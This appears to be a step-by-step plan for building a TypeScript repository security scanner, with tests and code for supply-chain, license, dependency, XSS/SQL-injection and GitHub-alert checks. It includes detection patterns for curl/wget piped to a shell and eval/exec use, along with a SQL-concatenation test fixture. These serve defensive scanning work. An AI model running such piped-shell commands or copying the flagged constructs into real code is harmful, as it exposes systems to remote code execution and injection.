Run: `npx vitest run src/lib/security/scanners/__tests__/supply-chain.test.ts`
Expected: FAIL.

- [ ] **Step 3: Implement supply-chain scanner**

Create `src/lib/security/scanners/supply-chain.ts`:

```typescript
import { relative } from "path";
import { createFinding, walkFiles, readTextFile, getLineNumber, getCodeSnippet } from "./base";
import type { Finding } from "../types";

const TEST_ID = "supply-chain";
const TEST_NAME = "Supply Chain Risks";

const PATTERNS: { pattern: RegExp; label: string; severity: Finding["severity"]; remediation: string }[] = [
  {
    pattern: /curl\s+[^\n]*\|\s*(bash|sh|zsh)/g,
    label: "curl piped to shell",
    severity: "critical",
    remediation: "Download scripts to a file first, inspect them, then execute. Never pipe untrusted URLs directly to a shell.",
  },
  {
    pattern: /wget\s+[^\n]*\|\s*(bash|sh|zsh)/g,
    label: "wget piped to shell",
    severity: "critical",
    remediation: "Download scripts to a file first, inspect them, then execute.",
  },
  {
    pattern: /\beval\s*\(/g,
    label: "eval() usage — potential code injection",
    severity: "high",
    remediation: "Avoid eval(). Use safer alternatives like JSON.parse() or Function constructors with validated input.",
  },
  {
    pattern: /\bexec\s*\(/g,
    label: "exec() usage — potential command injection",
    severity: "high",
    remediation: "Use execFile() with argument arrays instead of exec() with string interpolation.",
  },
  {
    pattern: /\bFunction\s*\(/g,
    label: "Function() constructor — dynamic code execution",
    severity: "high",
    remediation: "Avoid dynamic code construction. Use static imports or validated configuration.",
  },
  {
    pattern: /base64_decode/g,
    label: "base64_decode obfuscation signal",
    severity: "medium",
    remediation: "Review whether base64 decoding is hiding malicious payloads. Ensure decoded content is validated.",
  },
  {
    pattern: /fromCharCode/g,
    label: "fromCharCode obfuscation signal",
    severity: "medium",
    remediation: "String.fromCharCode can be used to obfuscate malicious code. Review the surrounding context.",
  },
];

export async function scanSupplyChain(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const files = await walkFiles(repoDir);

  for (const filePath of files) {
    const relPath = relative(repoDir, filePath);
    const content = await readTextFile(filePath);
    if (!content) continue;

    for (const { pattern, label, severity, remediation } of PATTERNS) {
      pattern.lastIndex = 0;
      let match;
      while ((match = pattern.exec(content)) !== null) {
        const line = getLineNumber(content, match.index);
        findings.push(createFinding(TEST_ID, TEST_NAME, severity, `${label} in ${relPath}`, {
          file: relPath,
          line,
          codeSnippet: getCodeSnippet(content, line),
          remediation,
        }));
      }
    }
  }

  return findings;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/supply-chain.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/supply-chain.ts src/lib/security/scanners/__tests__/supply-chain.test.ts
git commit -m "feat(security): add supply chain risks scanner"
```

---

### Task 6c: License Compliance Scanner

**Files:**
- Create: `src/lib/security/scanners/license.ts`
- Create: `src/lib/security/scanners/__tests__/license.test.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/license.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanLicense } from "../license";

describe("scanLicense", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "license-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects MIT license", async () => {
    await writeFile(join(testDir, "LICENSE"), "MIT License\n\nCopyright (c) 2024 Test");
    const findings = await scanLicense(testDir);
    expect(findings.some((f) => f.severity === "info" && f.message.includes("MIT"))).toBe(true);
  });

  it("flags missing LICENSE file as high", async () => {
    await writeFile(join(testDir, "index.ts"), "export {};");
    const findings = await scanLicense(testDir);
    expect(findings.some((f) => f.severity === "high" && f.message.includes("No license"))).toBe(true);
  });

  it("detects SECURITY.md as positive signal", async () => {
    await writeFile(join(testDir, "LICENSE"), "MIT License\nCopyright 2024");
    await writeFile(join(testDir, "SECURITY.md"), "# Security Policy\nReport issues to...");
    const findings = await scanLicense(testDir);
    expect(findings.some((f) => f.severity === "info" && f.message.includes("SECURITY.md"))).toBe(true);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/license.test.ts`
Expected: FAIL.

- [ ] **Step 3: Implement license scanner**

Create `src/lib/security/scanners/license.ts`:

```typescript
import { readdir, readFile } from "fs/promises";
import { join } from "path";
import { createFinding } from "./base";
import type { Finding } from "../types";

const TEST_ID = "license";
const TEST_NAME = "License Compliance";

const LICENSE_FILES = ["LICENSE", "LICENSE.md", "LICENSE.txt", "LICENCE", "COPYING"];
const LICENSE_TYPES: { pattern: RegExp; name: string }[] = [
  { pattern: /MIT License/i, name: "MIT" },
  { pattern: /Apache License.*2\.0/i, name: "Apache-2.0" },
  { pattern: /GNU GENERAL PUBLIC LICENSE.*Version 3/i, name: "GPL-3.0" },
  { pattern: /GNU GENERAL PUBLIC LICENSE.*Version 2/i, name: "GPL-2.0" },
  { pattern: /BSD 3-Clause/i, name: "BSD-3-Clause" },
  { pattern: /BSD 2-Clause/i, name: "BSD-2-Clause" },
  { pattern: /ISC License/i, name: "ISC" },
  { pattern: /Mozilla Public License.*2\.0/i, name: "MPL-2.0" },
  { pattern: /GNU AFFERO GENERAL PUBLIC/i, name: "AGPL-3.0" },
  { pattern: /GNU LESSER GENERAL PUBLIC/i, name: "LGPL" },
];

export async function scanLicense(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const entries = await readdir(repoDir);

  // Check for license file
  const licenseFile = entries.find((e) => LICENSE_FILES.includes(e.toUpperCase()) || LICENSE_FILES.includes(e));
  if (licenseFile) {
    const content = await readFile(join(repoDir, licenseFile), "utf-8");
    const detected = LICENSE_TYPES.find((lt) => lt.pattern.test(content));
    findings.push(createFinding(TEST_ID, TEST_NAME, "info",
      detected ? `${detected.name} license detected in ${licenseFile}` : `License file found (${licenseFile}) but type could not be determined`, {
        file: licenseFile,
      }));
  } else {
    findings.push(createFinding(TEST_ID, TEST_NAME, "high",
      "No license file found in repository root", {
        remediation: "Add a LICENSE file. Without a license, the code is under exclusive copyright by default.",
      }));
  }

  // Check for SECURITY.md
  const hasSecurityMd = entries.some((e) => e.toUpperCase() === "SECURITY.MD");
  if (hasSecurityMd) {
    findings.push(createFinding(TEST_ID, TEST_NAME, "info", "SECURITY.md found — security policy is documented", {
      file: "SECURITY.md",
    }));
  }

  return findings;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/license.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/license.ts src/lib/security/scanners/__tests__/license.test.ts
git commit -m "feat(security): add license compliance scanner"
```

---

### Task 6d: Dependency Health Scanner

**Files:**
- Create: `src/lib/security/scanners/dependency-health.ts`
- Create: `src/lib/security/scanners/__tests__/dependency-health.test.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/dependency-health.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanDependencyHealth } from "../dependency-health";

describe("scanDependencyHealth", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "dep-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects missing lockfile when package.json exists", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({ name: "test", dependencies: { lodash: "^4.0.0" } }));
    const findings = await scanDependencyHealth(testDir);
    expect(findings.some((f) => f.severity === "high" && f.message.includes("lockfile"))).toBe(true);
  });

  it("detects unpinned deps", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({ name: "test", dependencies: { lodash: "^4.0.0", express: "~5.0.0" } }));
    await writeFile(join(testDir, "package-lock.json"), "{}");
    const findings = await scanDependencyHealth(testDir);
    expect(findings.some((f) => f.severity === "medium" && f.message.includes("unpinned"))).toBe(true);
  });

  it("detects git dependencies", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({ name: "test", dependencies: { mylib: "git+https://github.com/x/y.git" } }));
    await writeFile(join(testDir, "package-lock.json"), "{}");
    const findings = await scanDependencyHealth(testDir);
    expect(findings.some((f) => f.severity === "high" && f.message.includes("git"))).toBe(true);
  });

  it("returns info for properly pinned deps", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({ name: "test", dependencies: { lodash: "4.17.21" } }));
    await writeFile(join(testDir, "package-lock.json"), "{}");
    const findings = await scanDependencyHealth(testDir);
    const nonInfo = findings.filter((f) => f.severity !== "info");
    expect(nonInfo).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/dependency-health.test.ts`
Expected: FAIL.

- [ ] **Step 3: Implement dependency-health scanner**

Create `src/lib/security/scanners/dependency-health.ts`:

```typescript
import { readdir, readFile } from "fs/promises";
import { join } from "path";
import { createFinding } from "./base";
import type { Finding } from "../types";

const TEST_ID = "dependency-health";
const TEST_NAME = "Dependency Health";

const LOCKFILES = ["package-lock.json", "yarn.lock", "pnpm-lock.yaml", "Cargo.lock", "uv.lock", "poetry.lock", "go.sum", "Gemfile.lock", "Pipfile.lock"];

export async function scanDependencyHealth(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const entries = await readdir(repoDir);

  // Check for package.json
  const hasPkgJson = entries.includes("package.json");
  if (!hasPkgJson) return findings;

  // Check for lockfile
  const foundLockfiles = LOCKFILES.filter((lf) => entries.includes(lf));
  if (foundLockfiles.length === 0) {
    findings.push(createFinding(TEST_ID, TEST_NAME, "high", "No lockfile found — dependency versions are not locked", {
      remediation: "Run `npm install` to generate package-lock.json. Commit the lockfile to ensure reproducible builds.",
    }));
  } else if (foundLockfiles.length > 1) {
    findings.push(createFinding(TEST_ID, TEST_NAME, "medium",
      `Multiple lockfiles found (${foundLockfiles.join(", ")}) — conflicting package managers`, {
        remediation: "Use a single package manager. Remove extra lockfiles to avoid confusion.",
      }));
  }

  // Check package.json for unpinned/git deps
  try {
    const content = await readFile(join(repoDir, "package.json"), "utf-8");
    const pkg = JSON.parse(content);
    const allDeps = { ...pkg.dependencies, ...pkg.devDependencies };

    let unpinnedCount = 0;
    for (const [name, version] of Object.entries(allDeps)) {
      const v = version as string;
      if (v.startsWith("git+") || v.startsWith("github:") || v.includes("github.com")) {
        findings.push(createFinding(TEST_ID, TEST_NAME, "high",
          `Git dependency "${name}": ${v} — mutable source`, {
            file: "package.json",
            remediation: `Pin ${name} to a specific version from a registry instead of a git reference.`,
          }));
      } else if (/^[\^~>]/.test(v)) {
        unpinnedCount++;
      }
    }

    if (unpinnedCount > 0) {
      findings.push(createFinding(TEST_ID, TEST_NAME, "medium",
        `${unpinnedCount} unpinned dependencies found (using ^, ~, or > ranges)`, {
          file: "package.json",
          remediation: "Pin dependencies to exact versions for reproducible builds. Use lockfile for transitive dependency pinning.",
        }));
    } else if (Object.keys(allDeps).length > 0) {
      findings.push(createFinding(TEST_ID, TEST_NAME, "info", "All dependencies are pinned to exact versions"));
    }
  } catch { /* invalid JSON, skip */ }

  return findings;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/dependency-health.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/dependency-health.ts src/lib/security/scanners/__tests__/dependency-health.test.ts
git commit -m "feat(security): add dependency health scanner"
```

---

### Task 6e: Custom Rules Scanner

**Files:**
- Create: `src/lib/security/scanners/custom-rules.ts`
- Create: `src/lib/security/scanners/__tests__/custom-rules.test.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/custom-rules.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm, mkdir } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanCustomRules } from "../custom-rules";

describe("scanCustomRules", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "custom-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects innerHTML usage", async () => {
    await writeFile(join(testDir, "app.js"), 'el.innerHTML = userInput;');
    const findings = await scanCustomRules(testDir);
    expect(findings.some((f) => f.message.includes("innerHTML"))).toBe(true);
  });

  it("detects dangerouslySetInnerHTML", async () => {
    await writeFile(join(testDir, "comp.tsx"), '<div dangerouslySetInnerHTML={{ __html: data }} />');
    const findings = await scanCustomRules(testDir);
    expect(findings.some((f) => f.message.includes("dangerouslySetInnerHTML"))).toBe(true);
  });

  it("detects SQL string concatenation", async () => {
    await writeFile(join(testDir, "db.ts"), 'const q = "SELECT * FROM users WHERE id = " + userId;');
    const findings = await scanCustomRules(testDir);
    expect(findings.some((f) => f.message.toLowerCase().includes("sql"))).toBe(true);
  });

  it("detects hardcoded http:// URLs", async () => {
    await writeFile(join(testDir, "config.ts"), 'const api = "http://production.example.com/api";');
    const findings = await scanCustomRules(testDir);
    expect(findings.some((f) => f.message.includes("http://"))).toBe(true);
  });

  it("ignores localhost http URLs", async () => {
    await writeFile(join(testDir, "dev.ts"), 'const api = "http://localhost:3000/api";');
    const findings = await scanCustomRules(testDir);
    expect(findings.filter((f) => f.message.includes("http://"))).toHaveLength(0);
  });

  it("returns empty for clean code", async () => {
    await writeFile(join(testDir, "clean.ts"), 'export const x = 1;');
    const findings = await scanCustomRules(testDir);
    expect(findings).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/custom-rules.test.ts`
Expected: FAIL.

- [ ] **Step 3: Implement custom-rules scanner**

Create `src/lib/security/scanners/custom-rules.ts`:

```typescript
import { relative } from "path";
import { createFinding, walkFiles, readTextFile, getLineNumber, getCodeSnippet } from "./base";
import type { Finding } from "../types";

const TEST_ID = "custom-rules";
const TEST_NAME = "Custom Rules";

const XSS_PATTERNS: { pattern: RegExp; label: string }[] = [
  { pattern: /\.innerHTML\s*=/g, label: "innerHTML assignment — potential XSS" },
  { pattern: /dangerouslySetInnerHTML/g, label: "dangerouslySetInnerHTML usage — potential XSS" },
  { pattern: /document\.write\s*\(/g, label: "document.write() — potential XSS" },
];

const SQL_PATTERNS: { pattern: RegExp; label: string }[] = [
  { pattern: /["']SELECT\s.*FROM\s.*["']\s*\+/gi, label: "SQL string concatenation — potential injection" },
  { pattern: /["']INSERT\s+INTO\s.*["']\s*\+/gi, label: "SQL string concatenation — potential injection" },
  { pattern: /["']UPDATE\s.*SET\s.*["']\s*\+/gi, label: "SQL string concatenation — potential injection" },
  { pattern: /["']DELETE\s+FROM\s.*["']\s*\+/gi, label: "SQL string concatenation — potential injection" },
];

// Matches http:// URLs but NOT localhost, 127.0.0.1, or 0.0.0.0
const HTTP_PATTERN = /["']http:\/\/(?!localhost|127\.0\.0\.1|0\.0\.0\.0)[^"'\s]+["']/g;

export async function scanCustomRules(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const files = await walkFiles(repoDir);

  for (const filePath of files) {
    const relPath = relative(repoDir, filePath);
    const content = await readTextFile(filePath);
    if (!content) continue;

    // XSS patterns
    for (const { pattern, label } of XSS_PATTERNS) {
      pattern.lastIndex = 0;
      let match;
      while ((match = pattern.exec(content)) !== null) {
        const line = getLineNumber(content, match.index);
        findings.push(createFinding(TEST_ID, TEST_NAME, "high", `${label} in ${relPath}`, {
          file: relPath, line,
          codeSnippet: getCodeSnippet(content, line),
          remediation: "Sanitize user input before inserting into the DOM. Use textContent or a sanitization library.",
        }));
      }
    }

    // SQL injection patterns
    for (const { pattern, label } of SQL_PATTERNS) {
      pattern.lastIndex = 0;
      let match;
      while ((match = pattern.exec(content)) !== null) {
        const line = getLineNumber(content, match.index);
        findings.push(createFinding(TEST_ID, TEST_NAME, "high", `${label} in ${relPath}`, {
          file: relPath, line,
          codeSnippet: getCodeSnippet(content, line),
          remediation: "Use parameterized queries or an ORM instead of string concatenation for SQL.",
        }));
      }
    }

    // Hardcoded HTTP URLs
    HTTP_PATTERN.lastIndex = 0;
    let httpMatch;
    while ((httpMatch = HTTP_PATTERN.exec(content)) !== null) {
      const line = getLineNumber(content, httpMatch.index);
      findings.push(createFinding(TEST_ID, TEST_NAME, "low", `Hardcoded http:// URL in ${relPath}: ${httpMatch[0]}`, {
        file: relPath, line,
        codeSnippet: getCodeSnippet(content, line),
        remediation: "Use https:// instead of http:// to prevent man-in-the-middle attacks.",
      }));
    }
  }

  return findings;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/custom-rules.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/custom-rules.ts src/lib/security/scanners/__tests__/custom-rules.test.ts
git commit -m "feat(security): add custom rules scanner (XSS, SQL injection, HTTP URLs)"
```

---

### Task 7: GitHub API Scanners (dependabot, code-scanning, sbom)

**Files:**
- Create: `src/lib/security/scanners/dependabot.ts`
- Create: `src/lib/security/scanners/code-scanning.ts`
- Create: `src/lib/security/scanners/sbom.ts`
- Create: `src/lib/security/scanners/__tests__/dependabot.test.ts`
- Create: `src/lib/security/scanners/__tests__/code-scanning.test.ts`
- Create: `src/lib/security/scanners/__tests__/sbom.test.ts`

These scanners take an Octokit instance + owner/repo instead of a directory path. They call GitHub API endpoints and transform results into `Finding[]`.

- [ ] **Step 1: Write test for dependabot scanner**

Create `src/lib/security/scanners/__tests__/dependabot.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect } from "vitest";
import { scanDependabot } from "../dependabot";

function mockOctokit(alerts: unknown[], error?: { status: number }) {
  return {
    rest: {
      dependabot: {
        listAlertsForRepo: error
          ? () => Promise.reject(error)
          : () => Promise.resolve({ data: alerts }),
      },
    },
  } as any;
}

describe("scanDependabot", () => {
  it("transforms alerts into findings with correct severity", async () => {
    const findings = await scanDependabot(mockOctokit([{
      security_vulnerability: { severity: "high", package: { name: "lodash", ecosystem: "npm" } },
      security_advisory: { summary: "Prototype Pollution in lodash", description: "Update to 4.17.21" },
    }]), "owner", "repo");
    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe("high");
    expect(findings[0].message).toContain("lodash");
  });

  it("returns info finding for 404 (not enabled)", async () => {
    const findings = await scanDependabot(mockOctokit([], { status: 404 }), "owner", "repo");
    expect(findings[0].severity).toBe("info");
    expect(findings[0].message).toContain("not enabled");
  });

  it("returns info finding for 403 (no access)", async () => {
    const findings = await scanDependabot(mockOctokit([], { status: 403 }), "owner", "repo");
    expect(findings[0].severity).toBe("info");
    expect(findings[0].message).toContain("permissions");
  });

  it("returns empty for no alerts", async () => {
    const findings = await scanDependabot(mockOctokit([]), "owner", "repo");
    expect(findings).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Write test for code-scanning scanner**

Create `src/lib/security/scanners/__tests__/code-scanning.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect } from "vitest";
import { scanCodeScanning } from "../code-scanning";

function mockOctokit(alerts: unknown[], error?: { status: number }) {
  return {
    rest: {
      codeScanning: {
        listAlertsForRepo: error
          ? () => Promise.reject(error)
          : () => Promise.resolve({ data: alerts }),
      },
    },
  } as any;
}

describe("scanCodeScanning", () => {
  it("transforms alerts with tool name and rule ID", async () => {
    const findings = await scanCodeScanning(mockOctokit([{
      rule: { id: "js/xss", severity: "error", description: "Cross-site scripting" },
      tool: { name: "CodeQL" },
      most_recent_instance: { location: { path: "src/app.ts", start_line: 42 } },
    }]), "owner", "repo");
    expect(findings).toHaveLength(1);
    expect(findings[0].message).toContain("CodeQL");
    expect(findings[0].message).toContain("js/xss");
  });

  it("handles 404 gracefully", async () => {
    const findings = await scanCodeScanning(mockOctokit([], { status: 404 }), "owner", "repo");
    expect(findings[0].severity).toBe("info");
  });
});
```

- [ ] **Step 3: Write test for sbom scanner**

Create `src/lib/security/scanners/__tests__/sbom.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect } from "vitest";
import { scanSbom } from "../sbom";

function mockOctokit(sbom: unknown, error?: { status: number }) {
  return {
    rest: {
      dependencyGraph: {
        exportSbom: error
          ? () => Promise.reject(error)
          : () => Promise.resolve({ data: sbom }),
      },
    },
  } as any;
}

describe("scanSbom", () => {
  it("summarizes dependency count by ecosystem", async () => {
    const findings = await scanSbom(mockOctokit({
      sbom: { packages: [
        { name: "lodash", SPDXID: "SPDXRef-npm-lodash", externalRefs: [{ referenceType: "purl", referenceLocator: "pkg:npm/lodash@4.17.21" }] },
        { name: "express", SPDXID: "SPDXRef-npm-express", externalRefs: [{ referenceType: "purl", referenceLocator: "pkg:npm/express@4.18.2" }] },
      ]},
    }), "owner", "repo");
    expect(findings.some((f) => f.severity === "info" && f.message.includes("2"))).toBe(true);
  });

  it("handles 404 gracefully", async () => {
    const findings = await scanSbom(mockOctokit(null, { status: 404 }), "owner", "repo");
    expect(findings[0].severity).toBe("info");
  });
});
```

- [ ] **Step 4: Run all 3 tests to verify they fail**

Run: `npx vitest run src/lib/security/scanners/__tests__/dependabot.test.ts src/lib/security/scanners/__tests__/code-scanning.test.ts src/lib/security/scanners/__tests__/sbom.test.ts`
Expected: FAIL.

- [ ] **Step 5: Implement dependabot scanner**

`src/lib/security/scanners/dependabot.ts`:

```typescript
import { createFinding } from "./base";
import type { Finding } from "../types";
import type { Octokit } from "@octokit/rest";

const TEST_ID = "dependabot";
const TEST_NAME = "Dependabot Vulnerabilities";

export async function scanDependabot(
  octokit: Octokit,
  owner: string,
  repo: string
): Promise<Finding[]> {
  try {
    const { data: alerts } = await octokit.rest.dependabot.listAlertsForRepo({
      owner,
      repo,
      state: "open",
      per_page: 100,
    });

    return alerts.map((alert) => {
      const vuln = alert.security_vulnerability;
      const severity = (vuln?.severity || "medium") as Finding["severity"];
      const pkg = vuln?.package?.name || "unknown";
      const advisory = alert.security_advisory;

      return createFinding(TEST_ID, TEST_NAME, severity, `${advisory?.summary || "Vulnerability"} in ${pkg}`, {
        file: vuln?.package?.ecosystem || undefined,
        remediation: advisory?.description?.substring(0, 200) || `Update ${pkg} to a patched version`,
      });
    });
  } catch (err: unknown) {
    const status = (err as { status?: number }).status;
    if (status === 404) {
      return [createFinding(TEST_ID, TEST_NAME, "info", "Dependabot is not enabled for this repository")];
    }
    if (status === 403) {
      return [createFinding(TEST_ID, TEST_NAME, "info", "Insufficient permissions to access Dependabot alerts")];
    }
    return [createFinding(TEST_ID, TEST_NAME, "info", `GitHub API error: ${status || "unknown"}`)];
  }
}
```

- [ ] **Step 7: Implement code-scanning scanner**

Create `src/lib/security/scanners/code-scanning.ts`:

```typescript
import { createFinding } from "./base";
import type { Finding } from "../types";
import type { Octokit } from "@octokit/rest";

const TEST_ID = "code-scanning";
const TEST_NAME = "Code Scanning Alerts";

const SEVERITY_MAP: Record<string, Finding["severity"]> = {
  error: "high", warning: "medium", note: "low",
};

export async function scanCodeScanning(octokit: Octokit, owner: string, repo: string): Promise<Finding[]> {
  try {
    const { data: alerts } = await octokit.rest.codeScanning.listAlertsForRepo({
      owner, repo, state: "open", per_page: 100,
    });
    return alerts.map((alert) => {
      const severity = SEVERITY_MAP[alert.rule?.severity || "note"] || "medium";
      const tool = alert.tool?.name || "unknown";
      const ruleId = alert.rule?.id || "";
      const loc = alert.most_recent_instance?.location;
      return createFinding(TEST_ID, TEST_NAME, severity,
        `[${tool}] ${ruleId}: ${alert.rule?.description || "Code scanning alert"}`, {
          file: loc?.path,
          line: loc?.start_line,
          remediation: `Review and fix the ${tool} finding for rule ${ruleId}.`,
        });
    });
  } catch (err: unknown) {
    const status = (err as { status?: number }).status;
    if (status === 404) return [createFinding(TEST_ID, TEST_NAME, "info", "Code scanning is not enabled for this repository")];
    if (status === 403) return [createFinding(TEST_ID, TEST_NAME, "info", "Insufficient permissions to access code scanning alerts")];
    return [createFinding(TEST_ID, TEST_NAME, "info", `GitHub API error: ${status || "unknown"}`)];
  }
}
```

- [ ] **Step 8: Implement sbom scanner**

Create `src/lib/security/scanners/sbom.ts`:

```typescript
import { createFinding } from "./base";
import type { Finding } from "../types";
import type { Octokit } from "@octokit/rest";

const TEST_ID = "sbom";
const TEST_NAME = "SBOM / Dependency Inventory";

export async function scanSbom(octokit: Octokit, owner: string, repo: string): Promise<Finding[]> {
  try {
    const { data } = await octokit.rest.dependencyGraph.exportSbom({ owner, repo });
    const packages = data?.sbom?.packages || [];
    const totalCount = packages.length;

    // Count by ecosystem from purl
    const ecosystems: Record<string, number> = {};
    for (const pkg of packages) {
      const purl = pkg.externalRefs?.find((r: { referenceType: string }) => r.referenceType === "purl")?.referenceLocator || "";
      const eco = purl.match(/^pkg:([^/]+)/)?.[1] || "unknown";
      ecosystems[eco] = (ecosystems[eco] || 0) + 1;
    }

    const summary = Object.entries(ecosystems)
      .sort(([, a], [, b]) => b - a)
      .map(([eco, count]) => `${eco}: ${count}`)
      .join(", ");

    return [createFinding(TEST_ID, TEST_NAME, "info",
      `${totalCount} dependencies found (${summary})`)];
  } catch (err: unknown) {
    const status = (err as { status?: number }).status;
    if (status === 404) return [createFinding(TEST_ID, TEST_NAME, "info", "SBOM export is not available for this repository")];
    if (status === 403) return [createFinding(TEST_ID, TEST_NAME, "info", "Insufficient permissions to export SBOM")];
    return [createFinding(TEST_ID, TEST_NAME, "info", `GitHub API error: ${status || "unknown"}`)];
  }
}
```

- [ ] **Step 9: Run all tests to verify they pass**

Run: `npx vitest run src/lib/security/scanners/__tests__/dependabot.test.ts src/lib/security/scanners/__tests__/code-scanning.test.ts src/lib/security/scanners/__tests__/sbom.test.ts`

Expected: PASS.

- [ ] **Step 7: Commit**

```bash
git add src/lib/security/scanners/dependabot.ts src/lib/security/scanners/code-scanning.ts src/lib/security/scanners/sbom.ts src/lib/security/scanners/__tests__/
git commit -m "feat(security): add GitHub API scanners (dependabot, code-scanning, sbom)"
```

---

### Task 8: Scanner Registry

**Files:**
- Create: `src/lib/security/scanners/index.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/index.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { getLocalScanner, getGitHubScanner, LOCAL_SCANNER_IDS, GITHUB_SCANNER_IDS } from "../index";

describe("scanner registry", () => {
  it("registers all 6 local scanners", () => {
    expect(LOCAL_SCANNER_IDS).toHaveLength(6);
    for (const id of LOCAL_SCANNER_IDS) {
      expect(getLocalScanner(id)).toBeTypeOf("function");
    }
  });

  it("registers all 3 GitHub scanners", () => {
    expect(GITHUB_SCANNER_IDS).toHaveLength(3);
    for (const id of GITHUB_SCANNER_IDS) {
      expect(getGitHubScanner(id)).toBeTypeOf("function");
    }
  });

  it("returns undefined for unknown scanner ID", () => {
    expect(getLocalScanner("unknown" as never)).toBeUndefined();
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/index.test.ts`

Expected: FAIL.

- [ ] **Step 3: Implement registry**

Create `src/lib/security/scanners/index.ts`:

```typescript
import type { Finding } from "../types";
import type { ScanTestId } from "../types";
import type { Octokit } from "@octokit/rest";
import { scanSecrets } from "./secrets";
import { scanExecutables } from "./executables";
import { scanSupplyChain } from "./supply-chain";
import { scanLicense } from "./license";
import { scanDependencyHealth } from "./dependency-health";
import { scanCustomRules } from "./custom-rules";
import { scanDependabot } from "./dependabot";
import { scanCodeScanning } from "./code-scanning";
import { scanSbom } from "./sbom";

type LocalScanner = (repoDir: string) => Promise<Finding[]>;
type GitHubScanner = (octokit: Octokit, owner: string, repo: string) => Promise<Finding[]>;

const localScanners: Record<string, LocalScanner> = {
  secrets: scanSecrets,
  executables: scanExecutables,
  "supply-chain": scanSupplyChain,
  license: scanLicense,
  "dependency-health": scanDependencyHealth,
  "custom-rules": scanCustomRules,
};

const githubScanners: Record<string, GitHubScanner> = {
  dependabot: scanDependabot,
  "code-scanning": scanCodeScanning,
  sbom: scanSbom,
};

export const LOCAL_SCANNER_IDS = Object.keys(localScanners) as ScanTestId[];
export const GITHUB_SCANNER_IDS = Object.keys(githubScanners) as ScanTestId[];

export function getLocalScanner(id: string): LocalScanner | undefined {
  return localScanners[id];
}

export function getGitHubScanner(id: string): GitHubScanner | undefined {
  return githubScanners[id];
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/index.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/index.ts src/lib/security/scanners/__tests__/index.test.ts
git commit -m "feat(security): add scanner registry"
```

---

## Chunk 3: Clone, Orchestrator, and API Routes

### Task 9: Git Clone to Quarantine

**Files:**
- Create: `src/lib/security/clone.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/__tests__/clone.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, vi, afterEach } from "vitest";
import { cloneToQuarantine, cleanupQuarantine } from "../clone";
import { existsSync } from "fs";

// These tests use the real filesystem but mock git
vi.mock("child_process", async () => {
  const actual = await vi.importActual("child_process");
  return {
    ...actual,
    execSync: vi.fn().mockImplementation((cmd: string) => {
      if (cmd.includes("git clone")) {
        // Simulate clone by creating directory
        const fs = require("fs");
        const match = cmd.match(/"([^"]+)"\s*$/);
        if (match) fs.mkdirSync(match[1], { recursive: true });
        return Buffer.from("");
      }
      return Buffer.from("0");
    }),
  };
});

describe("cloneToQuarantine", () => {
  let quarantineDir: string | null = null;

  afterEach(async () => {
    if (quarantineDir) {
      await cleanupQuarantine(quarantineDir);
      quarantineDir = null;
    }
  });

  it("creates a temp directory for the clone", async () => {
